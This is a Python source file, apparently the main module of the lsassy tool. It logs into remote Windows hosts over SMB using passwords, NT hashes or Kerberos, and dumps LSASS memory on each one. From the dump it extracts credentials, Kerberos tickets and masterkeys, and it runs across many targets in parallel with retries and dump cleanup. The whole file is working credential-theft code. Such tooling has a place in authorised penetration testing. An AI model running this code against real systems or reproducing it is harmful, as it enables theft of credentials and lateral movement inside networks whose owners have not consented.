import json
import queue
import signal
import sys
import threading
import time
from contextlib import contextmanager
from queue import Queue

from lsassy.dumper import Dumper
from lsassy.impacketfile import ImpacketFile
from lsassy.logger import lsassy_logger
from lsassy.parser import Parser
from lsassy.result import AttemptOutcome, ResultSummary, TargetResult
from lsassy.retry import ErrorType, Failure, RetryPolicy, run_with_retry
from lsassy.session import Session
from lsassy.utils import get_targets
from lsassy.writer import Writer

lock = threading.RLock()

# Keeps a burst of targets from all opening dumps at once.  The value is a
# ceiling, not a floor: explicit --max-concurrency values above --threads are
# capped by the number of workers.
DEFAULT_MAX_CONCURRENCY = 10


class ConcurrencyLimiter:
    """Bound the number of simultaneously active dump attempts."""

    def __init__(self, max_concurrency):
        self.max_concurrency = max(1, int(max_concurrency))
        self._semaphore = threading.BoundedSemaphore(self.max_concurrency)
        self._lock = threading.Lock()
        self.active = 0
        self.peak_active = 0

    @contextmanager
    def slot(self):
        self._semaphore.acquire()
        with self._lock:
            self.active += 1
            self.peak_active = max(self.peak_active, self.active)
        try:
            yield self
        finally:
            with self._lock:
                self.active -= 1
            self._semaphore.release()


# Descriptive alias used by library integrations.
DumpConcurrencyLimiter = ConcurrencyLimiter


class Worker(threading.Thread):
    def __init__(
        self,
        task_q,
        results=None,
        results_lock=None,
    ):
        super().__init__()
        self.task_q = task_q
        self.shutdown_flag = threading.Event()
        self.results = results
        self.results_lock = results_lock or threading.Lock()

    def run(self):
        while not self.shutdown_flag.is_set():
            """
            GO back to the beginning of the loop to check for ctrl+c events using timeout trick
            """
            try:
                worker_lsassy = self.task_q.get(timeout=1)
            except queue.Empty:
                time.sleep(1)
                continue
            self.name = worker_lsassy.target
            result = None
            try:
                result = worker_lsassy.run()
            except KeyboardInterrupt:
                result = None
            except Exception as e:
                lsassy_logger.error(
                    "An unknown error has occurred on {}".format(worker_lsassy.target),
                    exc_info=True,
                )
                result = TargetResult(
                    target=worker_lsassy.target,
                    success=False,
                    failure=Failure.from_exception("worker", e),
                )
            finally:
                # Record the result before task_done() so a waiting
                # task_q.join() cannot return with a missing summary entry.
                if result is not None and self.results is not None:
                    with self.results_lock:
                        self.results.append(result)
                self.task_q.task_done()


class ThreadPool:
    def __init__(self, targets, arguments):
        self.targets = get_targets(targets)
        self.arguments = arguments
        self.threads = []
        self.max_threads = max(1, int(getattr(arguments, "threads", 10) or 10))
        configured_concurrency = getattr(arguments, "max_concurrency", None)
        if configured_concurrency in (None, 0, ""):
            configured_concurrency = getattr(arguments, "concurrency", None)
        if configured_concurrency in (None, 0, ""):
            configured_concurrency = min(self.max_threads, DEFAULT_MAX_CONCURRENCY)
        self.max_concurrency = max(
            1, min(int(configured_concurrency), self.max_threads)
        )
        self.limiter = ConcurrencyLimiter(self.max_concurrency)
        self.task_q = Queue(self.max_threads)
        self.results = []
        self.results_lock = threading.Lock()
        self.summary = None
        lsassy_logger.no_color = getattr(self.arguments, "no_color", False)
        try:
            signal.signal(signal.SIGINT, self.interrupt_event)
            signal.signal(signal.SIGTERM, self.interrupt_event)
        except ValueError:
            # Signals can only be installed from the main thread.  Library
            # users embedding ThreadPool in another thread still get retries.
            pass

    def interrupt_event(self, signum, stack):
        lsassy_logger.error("**CTRL+C** QUITTING GRACEFULLY")
        self.stop()
        raise KeyboardInterrupt

    def stop(self):
        for thread in self.threads:
            thread.shutdown_flag.set()
        for thread in self.threads:
            thread.join()

    def isRunning(self):
        return any(thread.is_alive() for thread in self.threads)

    def get_summary(self):
        if self.summary is None:
            self.summary = ResultSummary(list(self.results))
        return self.summary

    def _print_summary(self, summary):
        if getattr(self.arguments, "quiet", False):
            return
        summary_format = getattr(self.arguments, "summary", "text")
        if (
            not getattr(self.arguments, "no_summary", False)
            and summary_format != "none"
        ):
            # Summary goes to stderr so json/grep output on stdout stays
            # machine-parseable.
            if summary_format == "json":
                print(summary.to_json(), file=sys.stderr)
            else:
                print(summary.format_text(), file=sys.stderr)

        summary_file = getattr(self.arguments, "summary_file", None)
        if summary_file:
            try:
                with open(summary_file, "w") as summary_fp:
                    json.dump(summary.to_dict(), summary_fp, ensure_ascii=False)
                    summary_fp.write("\n")
                print("Result summary saved to {}".format(summary_file), file=sys.stderr)
            except Exception as e:
                lsassy_logger.error(
                    "Unable to write result summary to {}: {}".format(
                        summary_file, e
                    )
                )

    def run(self):
        threading.current_thread().name = "[Core]"

        try:
            # Turn-on the worker threads
            for i in range(self.max_threads):
                thread = Worker(
                    self.task_q,
                    results=self.results,
                    results_lock=self.results_lock,
                )
                thread.daemon = True
                self.threads.append(thread)
                thread.start()

            instance_id = 1
            lsassy_logger.debug(f"Targets: {self.targets}")
            lsassy_logger.debug(
                "Worker threads: {} | max concurrent dumps: {}".format(
                    self.max_threads, self.max_concurrency
                )
            )
            for target in self.targets:
                self.task_q.put(
                    Lsassy(
                        target,
                        self.arguments,
                        instance_id,
                        limiter=self.limiter,
                    )
                )
                lsassy_logger.debug(f"Created target: {instance_id}: {target}")
                instance_id += 1

            # Block until all tasks are done
            self.task_q.join()
        except KeyboardInterrupt:
            lsassy_logger.error("Au revoir.")
        finally:
            for thread in self.threads:
                thread.shutdown_flag.set()
            self.summary = ResultSummary(list(self.results))
            self._print_summary(self.summary)
        return self.summary


class Lsassy:
    """
    Main class to extract credentials from one remote host. Can be used in different threads for parallelization
    """

    def __init__(self, target_name, arguments, thread_id=1, limiter=None):
        self.target = target_name
        self.args = arguments
        self.thread_id = thread_id
        self.limiter = limiter

    def _option_failure(self, stage, reason):
        return AttemptOutcome(
            success=False,
            failure=Failure(
                stage=stage,
                reason=reason,
                error_type=ErrorType.NON_RETRYABLE,
            ),
        )

    def _delete_dump(self, session, dumper, file):
        """Best-effort dump cleanup. Returns True when the file is gone."""
        try:
            if ImpacketFile.delete(
                session,
                file_path=file.get_file_path(),
                timeout=self.args.timeout,
            ):
                lsassy_logger.debug("Lsass dump deleted")
                return True
        except Exception:
            pass

        if dumper is not None:
            try:
                if ImpacketFile.delete(
                    session,
                    file_path=dumper.dump_path + dumper.dump_name,
                    timeout=self.args.timeout,
                ):
                    lsassy_logger.debug("Lsass dump deleted")
                    return True
            except Exception as e:
                lsassy_logger.debug(
                    "Potential issue while deleting lsass dump: {}".format(str(e))
                )
        return False

    def _run_once(self):
        """Run one complete target attempt and return a structured outcome."""
        session, file, dumper = None, None, None
        dump_created = False
        dump_cleanup_attempted = False
        source_ready = False

        def attempt():
            nonlocal session, file, dumper, dump_created
            nonlocal dump_cleanup_attempted, source_ready

            # Credential parsing
            username = self.args.username if self.args.username else ""
            password = self.args.password if self.args.password else ""

            lmhash, nthash = "", ""
            if not password and self.args.hashes:
                if ":" in self.args.hashes:
                    lmhash, nthash = self.args.hashes.split(":")
                else:
                    lmhash, nthash = (
                        "aad3b435b51404eeaad3b435b51404ee",
                        self.args.hashes,
                    )

            # Exec methods parsing
            exec_methods = self.args.exec.split(",") if self.args.exec else None

            # Dump modules options parsing
            options = (
                {
                    v.split("=", 1)[0]: v.split("=", 1)[1]
                    for v in self.args.options.split(",")
                }
                if self.args.options
                else {}
            )

            # Dump path checks
            dump_path = self.args.dump_path
            if dump_path:
                dump_path = dump_path.replace("/", "\\")
                if len(dump_path) > 1 and dump_path[1] == ":":
                    if dump_path[0] != "C":
                        lsassy_logger.error(
                            "Drive '{}' is not supported. 'C' drive only.".format(
                                dump_path[0]
                            )
                        )
                        return self._option_failure(
                            "options",
                            "drive '{}' is not supported (C drive only)".format(
                                dump_path[0]
                            ),
                        )
                    dump_path = dump_path[2:]
                if dump_path[-1] != "\\":
                    dump_path += "\\"

            parse_only = self.args.parse_only
            dump_only = self.args.dump_only
            if parse_only and dump_only:
                lsassy_logger.error("Incompatible options dump_only and parse_only")
                return self._option_failure(
                    "options", "incompatible options dump_only and parse_only"
                )
            keep_dump = self.args.keep_dump
            kerberos_dir = self.args.kerberos_dir
            masterkeys_file = self.args.masterkeys_file

            if parse_only and (dump_path is None or self.args.dump_name is None):
                lsassy_logger.error(
                    "--dump-path and --dump-name required for --parse-only option"
                )
                return self._option_failure(
                    "options",
                    "--dump-path and --dump-name required for --parse-only option",
                )

            session = Session()
            session.get_session(
                address=self.target,
                target_ip=self.target,
                port=self.args.port,
                lmhash=lmhash,
                nthash=nthash,
                username=username,
                password=password,
                domain=self.args.domain,
                aesKey=self.args.aesKey,
                dc_ip=self.args.dc_ip,
                kerberos=self.args.kerberos,
                timeout=self.args.timeout,
            )

            if session.smb_session is None:
                failure = session.last_failure or Failure(
                    stage="connect",
                    reason="couldn't connect to remote host",
                    error_type=ErrorType.RETRYABLE,
                )
                lsassy_logger.warning("Couldn't connect to remote host")
                return AttemptOutcome(success=False, failure=failure)

            credentials, tickets, masterkeys = [], [], []
            if not parse_only:
                loader = Dumper(
                    session, self.args.timeout, self.args.time_between_commands
                )
                dumper = loader.load(self.args.dump_method)
                if dumper is None:
                    return AttemptOutcome(
                        success=False,
                        failure=loader.last_failure
                        or Failure(
                            stage="load_module",
                            reason="unable to load dump module",
                            error_type=ErrorType.NON_RETRYABLE,
                        ),
                    )

                file = dumper.dump(
                    no_powershell=self.args.no_powershell,
                    exec_methods=exec_methods,
                    copy=self.args.copy,
                    dump_path=dump_path,
                    dump_name=self.args.dump_name,
                    **options,
                )
                if file is None:
                    failure = dumper.last_failure or loader.last_failure or Failure(
                        stage="dump",
                        reason="unable to dump lsass",
                        error_type=ErrorType.RETRYABLE,
                    )
                    lsassy_logger.error("Unable to dump lsass.")
                    return AttemptOutcome(success=False, failure=failure)
                dump_created = True
                source_ready = True
            else:
                file = ImpacketFile(session)
                if (
                    file.open(
                        share="C$",
                        path=dump_path,
                        file=self.args.dump_name,
                        timeout=self.args.timeout,
                    )
                    is None
                ):
                    failure = file.last_failure or Failure(
                        stage="dump_open",
                        reason="unable to open lsass dump",
                        error_type=ErrorType.RETRYABLE,
                    )
                    lsassy_logger.error("Unable to open lsass dump.")
                    return AttemptOutcome(success=False, failure=failure)
                source_ready = True

            if not dump_only:
                parser = Parser(self.target, file)
                parsed = parser.parse()
                if parsed is None:
                    failure = parser.last_failure or Failure(
                        stage="parse",
                        reason="unable to extract credentials from lsass dump",
                        error_type=ErrorType.RETRYABLE,
                    )
                    file.close()
                    if not parse_only and not keep_dump:
                        self._delete_dump(session, dumper, file)
                        dump_cleanup_attempted = True
                    return AttemptOutcome(
                        success=False,
                        failure=failure,
                        partial=source_ready,
                    )
                credentials, tickets, masterkeys = parsed

            cleanup_failure = None
            file.close()
            if not parse_only and not keep_dump:
                dump_cleanup_attempted = True
                if not self._delete_dump(session, dumper, file):
                    cleanup_failure = Failure(
                        stage="cleanup",
                        reason="lsass dump could not be removed",
                        error_type=ErrorType.NON_RETRYABLE,
                    )
            else:
                lsassy_logger.debug("Not deleting lsass dump")

            if not dump_only and credentials is None:
                lsassy_logger.error(
                    "Unable to extract credentials from lsass. Cleaning."
                )
                return AttemptOutcome(
                    success=False,
                    failure=Failure(
                        stage="parse",
                        reason="unable to extract credentials from lsass",
                        error_type=ErrorType.RETRYABLE,
                    ),
                    partial=source_ready,
                )

            if not dump_only:
                with lock:
                    output = Writer(credentials, tickets, masterkeys).write(
                        self.args.file_format,
                        self.args.format,
                        output_file=self.args.outfile,
                        quiet=self.args.quiet,
                        users_only=self.args.users,
                        tickets=not self.args.no_tickets,
                        masterkeys=self.args.masterkeys,
                        kerberos_dir=kerberos_dir,
                        masterkeys_file=masterkeys_file,
                    )
                if output is None:
                    return AttemptOutcome(
                        success=False,
                        failure=Failure(
                            stage="output",
                            reason="an error occurred while writing credentials",
                            error_type=ErrorType.NON_RETRYABLE,
                        ),
                        credentials=credentials,
                        tickets=tickets,
                        masterkeys=masterkeys,
                        partial=bool(credentials),
                    )

            return AttemptOutcome(
                success=True,
                failure=cleanup_failure,
                credentials=credentials,
                tickets=tickets,
                masterkeys=masterkeys,
                partial=cleanup_failure is not None,
            )

        try:
            if self.limiter is None:
                return attempt()
            with self.limiter.slot():
                return attempt()
        except KeyboardInterrupt:
            raise
        except Exception as e:
            lsassy_logger.error("An unknown error has occurred.", exc_info=True)
            return AttemptOutcome(
                success=False,
                failure=Failure.from_exception(
                    "unknown", e, reason=str(e), default=ErrorType.RETRYABLE
                ),
            )
        finally:
            lsassy_logger.debug("Cleaning...")
            lsassy_logger.debug("dumper: {}".format(dumper))
            lsassy_logger.debug("file: {}".format(file))
            lsassy_logger.debug("session: {}".format(session))
            try:
                if dumper is not None:
                    dumper.clean()
                    lsassy_logger.debug("Dumper cleaned")
            except Exception as e:
                lsassy_logger.debug(
                    "Potential issue while cleaning dumper: {}".format(str(e))
                )

            try:
                if file is not None:
                    file.close()
                    lsassy_logger.debug("File closed")
            except Exception as e:
                lsassy_logger.debug(
                    "Potential issue while closing file: {}".format(str(e))
                )

            try:
                if (
                    dump_created
                    and not dump_cleanup_attempted
                    and not self.args.parse_only
                    and not self.args.keep_dump
                    and session is not None
                    and file is not None
                ):
                    self._delete_dump(session, dumper, file)
            except Exception as e:
                lsassy_logger.debug(
                    "Potential issue while deleting lsass dump: {}".format(str(e))
                )

            try:
                if session is not None and session.smb_session is not None:
                    session.smb_session.close()
                    lsassy_logger.debug("SMB session closed")
            except Exception as e:
                lsassy_logger.debug(
                    "Potential issue while closing SMB session: {}".format(str(e))
                )

    def run(self):
        """
        Main method to dump credentials on a remote host.

        Retryable failures (transport/timeout/dump-not-ready) are retried with
        exponential backoff. Non-retryable failures (authentication, access,
        configuration) return immediately with their reason.
        """
        policy = RetryPolicy.from_args(self.args)
        started = time.monotonic()

        def attempt(_attempt_number):
            return self._run_once()

        def on_retry(attempt_number, failure, delay):
            reason = failure.reason if failure else "unknown error"
            lsassy_logger.warning(
                "Retrying {} after attempt {}/{} in {:.2f}s [{}]: {}".format(
                    self.target,
                    attempt_number,
                    policy.max_attempts,
                    delay,
                    failure.error_type.value if failure else "unknown",
                    reason,
                )
            )

        outcome = run_with_retry(attempt, policy, on_retry=on_retry)
        duration = time.monotonic() - started

        attempt_outcome = (
            outcome.value if isinstance(outcome.value, AttemptOutcome) else None
        )
        if attempt_outcome is None:
            attempt_outcome = AttemptOutcome(
                success=outcome.success, failure=outcome.failure
            )

        result = TargetResult.from_outcome(
            self.target,
            attempt_outcome,
            attempts=outcome.attempts,
            retries=outcome.retries,
            duration=duration,
            delays=outcome.delays,
            partial=attempt_outcome.partial,
        )
        if result.success:
            lsassy_logger.info(result.summary_line())
        else:
            lsassy_logger.error(result.summary_line())
        return result
